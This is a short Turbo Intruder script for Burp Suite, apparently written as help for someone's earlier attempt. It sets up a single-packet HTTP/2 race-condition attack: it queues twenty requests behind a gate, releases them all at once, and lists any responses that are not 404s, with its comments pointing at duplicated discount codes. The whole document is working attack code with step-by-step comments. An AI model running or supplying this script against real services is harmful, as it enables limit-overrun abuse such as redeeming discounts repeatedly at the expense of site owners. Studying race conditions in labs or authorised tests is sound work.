def queueRequests(target, wordlists):
    # 1. SETUP THE ENGINE
    # engine=Engine.BURP2 and concurrentConnections=1 are CRITICAL for 
    # the single-packet attack. It forces all requests down one HTTP/2 connection.
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)

    # 2. QUEUE THE REQUESTS (LOAD THE GUN)
    # We loop 20 times (or 50, if you want to match your previous attempt).
    # 'gate' is the key here. It tells the engine: "Do not send this yet. Wait here."
    for i in range(20):
        engine.queue(target.req, gate='race_gate')

    # 3. OPEN THE GATE (PULL THE TRIGGER)
    # This command releases all requests sitting at 'race_gate' instantly.
    # Because they are on one connection, they arrive at the server in the same millisecond.
    engine.openGate('race_gate')

def handleResponse(req, interesting):
    # This just helps you see the results in the table.
    # If the status is 200 (OK) or gives a specific discount code, show it.
    if req.status != 404:
        table.add(req)
